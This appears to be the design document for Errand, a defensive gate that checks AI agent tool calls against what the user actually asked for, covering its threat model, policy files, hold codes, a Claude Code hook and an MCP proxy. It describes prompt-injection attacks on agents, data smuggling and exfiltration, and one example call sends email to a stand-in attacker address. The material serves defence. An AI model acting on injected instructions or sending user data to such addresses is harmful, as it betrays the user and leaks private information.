# How it works

What the code does, for readers who want more than the [README](../README.md). Test results are in [EVIDENCE.md](EVIDENCE.md).

- [Threat model](#threat-model)
- [The four parts](#the-four-parts)
- [Decision, step by step](#decision-step-by-step)
- [Why a call is held](#why-a-call-is-held)
- [Claude Code hook](#claude-code-hook)
- [MCP proxy](#mcp-proxy)
- [From another language](#from-another-language)
- [Compared with other work](#compared-with-other-work)

## Threat model

The attacker writes some or all of what the agent reads: pages, emails, files, tool results. We assume this worked, so the attacker also picks every tool call the agent proposes, has read this source, and can try again as often as they like.

| Trusted | Not trusted |
| :- | :- |
| The user's own words | The model, and every call it proposes |
| The policy, written by whoever sets Errand up | Tool results, unless the policy marks that tool `trusted` |
| Errand's code, its records and the machine it runs on | Text the user pastes, when Errand can tell it is pasted |

Errand must see every tool call. A tool it does not sit in front of is not guarded.

It protects **actions**. It does not stop most reading, and it does not check whether the agent's answer is true. If the user points at a source ("pay the account in invoice.txt"), whoever controls that source controls the value.

## The four parts

**Policy.** A JSON file that describes the tools: [`office.json`](../policies/office.json) for the examples, [`claude-code.json`](../policies/claude-code.json) for the hook. Each tool either acts or only reads (`effect`), and its results are trusted or not (`output`). Each argument has a role:

| Role | Meaning |
| :- | :- |
| `target` | Decides who or what is affected: a recipient, an account, a path. Checked strictly |
| `content` | Free text, such as an email body. Screened on a best-effort basis |
| `ignore` | Does not matter, such as a timeout |

A tool that is not in the policy counts as one that acts, and an argument that is not described counts as a target. So a gap in the policy leads to a hold.

**Slip.** The list of actions the user asked for. [`compile()`](../src/compile.js) writes it from the request and the policy. It never sees tool output. Each argument gets one rule:

| Rule | Meaning | Example |
| :- | :- | :- |
| `is` | The user said the value | "Email **bob@acme.com**" |
| `from` | The user named the source that holds it | "the account **in invoice.txt**" |
| `content` | Free text, with the sources it may draw on | "a summary **of notes.txt**" |
| `open` | Left to the agent. `compile()` never writes this one | only in slips an application supplies |

See the slip for any request:

```sh
node bin/errand.js compile "Email bob@acme.com a summary of notes.txt." --policy policies/office.json
```

What the rules do not understand is left off the slip, so the gate holds it. Payments and deletions are read most strictly: every word must be understood, and the message may hold only plain orders. An application can also write its own slip, or have a model write one from the user's words alone. [`checkSlip()`](../src/core.js#L243) then rejects any value the user did not say.

**Ledger.** Every tool result, with the call it came from and whether it is trusted. The gate uses it in two ways. A `from` rule accepts a value only from the results the rule names. And when a call is held, the reason can say where the value came from.

**Receipt.** What was done, what was asked for and not done, and what was held, with the reasons. It is built from the slip and the log of calls, so the agent cannot change it. "Done" means Errand let the call through. It does not know whether the tool then failed.

The library and the [bridge](#from-another-language) return this receipt. The Claude Code hook has a `receipt` command that lists what you said, what was allowed and what was held. The MCP proxy has no receipt; it reports each held call to the agent and in its own log.

## Decision, step by step

[`Session.call()`](../src/core.js#L433) runs just before a tool would.

1. The arguments are copied as plain JSON. The check, the log and the tool all get this same copy. Invisible characters the user did not type are refused.
2. In a policy with `"gate": "after-untrusted"`, such as the one for Claude Code, everything is allowed until something untrusted has been read.
3. A tool that only reads is allowed, but a link must stand in full in the user's words or in something the agent read, unless the policy lists its site as known. A link the agent put together could carry data out. The office policy also keeps the agent to sites the user named.
4. A tool that acts needs an open step on the slip. Every target must satisfy its rule, and the step must not be used up.
5. Free text is searched for links, addresses, accounts and phone numbers that the user did not mention and that are not in a source the user named. It is also compared with private text the agent has read. Common encodings, such as base64, hex and percent signs, are undone first.
6. If all of this passes, the call is allowed and the step is used up.

There is no way to approve a held call. The user says something new, and that adds to the slip. A new message can also cancel: "do not send that email" closes the step.

## Why a call is held

Every hold has a code and a sentence for the user. The codes in the core:

| Code | Meaning | Source |
| :- | :- | :- |
| `NOT_ON_SLIP` | The user did not ask for this action | [core.js](../src/core.js#L421) |
| `NOT_WHAT_YOU_SAID` | The user gave a different value | [core.js](../src/core.js#L552) |
| `WRONG_SOURCE` | The value is not in the source the user pointed at | [core.js](../src/core.js#L569) |
| `TWO_ANSWERS` | That source gives more than one value | [core.js](../src/core.js#L574) |
| `MIXED_ITEMS` | The parts of one action come from different items | [core.js](../src/core.js#L531) |
| `ALREADY_DONE` | It ran as often as the user asked | [core.js](../src/core.js#L508) |
| `UNSAID` | The call sets something the user did not mention, such as a cc | [core.js](../src/core.js#L524) |
| `MISSING` | The call leaves out something the user asked for | [core.js](../src/core.js#L514) |
| `SMUGGLED` | Free text holds a link, address or account the user did not mention | [core.js](../src/core.js#L676) |
| `PRIVATE_TEXT` | Free text copies something private the agent read | [core.js](../src/core.js#L703) |
| `BUILT_ADDRESS` | The agent put a link together itself | [core.js](../src/core.js#L494) |
| `NEW_SITE` | The link goes to a site the user did not name | [core.js](../src/core.js#L496) |
| `LINK_AFTER_PRIVATE` | A link the user did not give, after private text was read | [core.js](../src/core.js#L499) |
| `HIDDEN_CHARS` | An argument has invisible or control characters | [core.js](../src/core.js#L408) |
| `BAD_ARGS` | The arguments have a form that cannot be checked | [core.js](../src/core.js#L402) |
| `TOO_LONG` | The text is too long, or has too many encoded parts, to check | [core.js](../src/core.js#L649) |

The hook adds its own:

| Code | Meaning | Source |
| :- | :- | :- |
| `GUARDED` | Touches Errand's program, records or settings. Held whoever asks | [hook.js](../src/hook.js#L613) |
| `TOLD_NOT_TO` | The user said not to run it | [hook.js](../src/hook.js#L628) |
| `OUTSIDE` | A file outside the project that the user did not name | [hook.js](../src/hook.js#L646) |
| `SENSITIVE` | A file that can make other things run, such as a CI file | [hook.js](../src/hook.js#L647) |
| `RUNS_NEW_CODE` | Would run code Claude edited after reading something untrusted | [hook.js](../src/hook.js#L562) |
| `MOVED` | Claude is in another folder than the one the user started in | [hook.js](../src/hook.js#L558) |
| `ODD_REPO` | git would take its settings from ordinary project files | [hook.js](../src/hook.js#L544) |
| `PRIVATE_FILE` | A push would send a file such as `.env` | [hook.js](../src/hook.js#L579) |
| `NO_UPSTREAM` | Errand cannot tell what a push would send | [hook.js](../src/hook.js#L576) |
| `PUSH_ALONE` | A push must be a command of its own | [hook.js](../src/hook.js#L574) |
| `BUSY` | A commit or push in the background, or while another still runs | [hook.js](../src/hook.js#L567) |

## Claude Code hook

[`hook.js`](../src/hook.js) is started by Claude Code for each event and keeps one record per session on disk.

| Event | What it does |
| :- | :- |
| `SessionStart` | Notes that it saw the session begin. A session it did not see begin counts as having read something untrusted |
| `UserPromptSubmit` | Writes the slip from the user's words. Blocks marked as pasted, and messages Claude Code generated, do not count as the user's |
| `PreToolUse` | Holds what the slip does not cover. Otherwise it says nothing, so Claude Code's own permission prompts still apply |
| `PostToolUse`, `PostToolUseFailure`, `PostToolBatch` | Records what was read, and whether it is trusted |
| `SubagentStop`, `Stop` | Remembers text the agent queued, so that it is not taken for the user's words later |

Shell commands get extra care, because a shell can do anything. [`shell.js`](../src/shell.js) understands plain words, quotes and commands joined with `|`, `&&`, `||` or `;`. A command with variables, wildcards or output to a file is not understood, and runs only if the user typed it.

If the check fails with an error, the call is refused. With `onFailure: "block"`, as in the [example settings](../examples/claude-code/settings.json), the same holds when the hook cannot start.

The hook runs as the same user as Claude, and its checks on shell commands compare text. It is not a sandbox. [What it allows and what it does not stop](../examples/claude-code/README.md#after-something-untrusted-was-read).

## MCP proxy

[`mcp.js`](../src/mcp.js) starts the real server and passes messages between it and the agent.

- The user's words come from a file. Adding a line is a new message. If earlier lines change, every call is held.
- A held call gets an error result, and the server never sees it. An allowed call is written out again from what was checked.
- Each tool's description is recorded the first time. A tool that changes, or appears later, is blocked.
- Duplicate JSON keys, batches and methods it does not know are refused.

[Setup and limits](../examples/mcp/README.md).

## From another language

`node bin/errand.js bridge` reads one JSON object per line and answers each with one line. The AgentDojo replay, written in Python, uses it.

```json
{"op":"new","policy":"policies/office.json","request":"Email bob@acme.com a summary of notes.txt."}
{"op":"observe","tool":"read_file","args":{"path":"notes.txt"},"output":"Launch is on Friday."}
{"op":"call","tool":"send_email","args":{"to":["eve@evil.example"],"subject":"Launch","body":"It is on Friday."}}
{"op":"receipt"}
```

`{"op":"user","request":"..."}` adds a new message from the user. `new` and `user` also take a `slip` of your own, which is checked against the request.

## Compared with other work

- [CaMeL](https://arxiv.org/abs/2503.18813) extracts the control and data flow from the trusted request, so untrusted data cannot change the plan.
- [PACT](https://arxiv.org/abs/2605.11039) gives each tool argument a role and tracks where its value came from.
- [SPILLWAY](https://arxiv.org/abs/2611.07222) is the closest. It admits a target only if it is in the user's task, in a typed field from a read-only tool, or covered by a delegation rule.

Errand's own choices are to accept a value only from the source *the user* pointed at, to stop when that source gives two answers, to count how often an action runs, to report what was not done, and to work as a drop-in for existing agents.

[TraceIntel](https://github.com/eshitakundu/traceintel), an earlier project by the same author, checks over MCP what a wallet agent is about to sign. There, the agent itself reports what the user asked for, so a hijacked agent can report a false request. Errand takes the request from the user, before the agent has read anything.
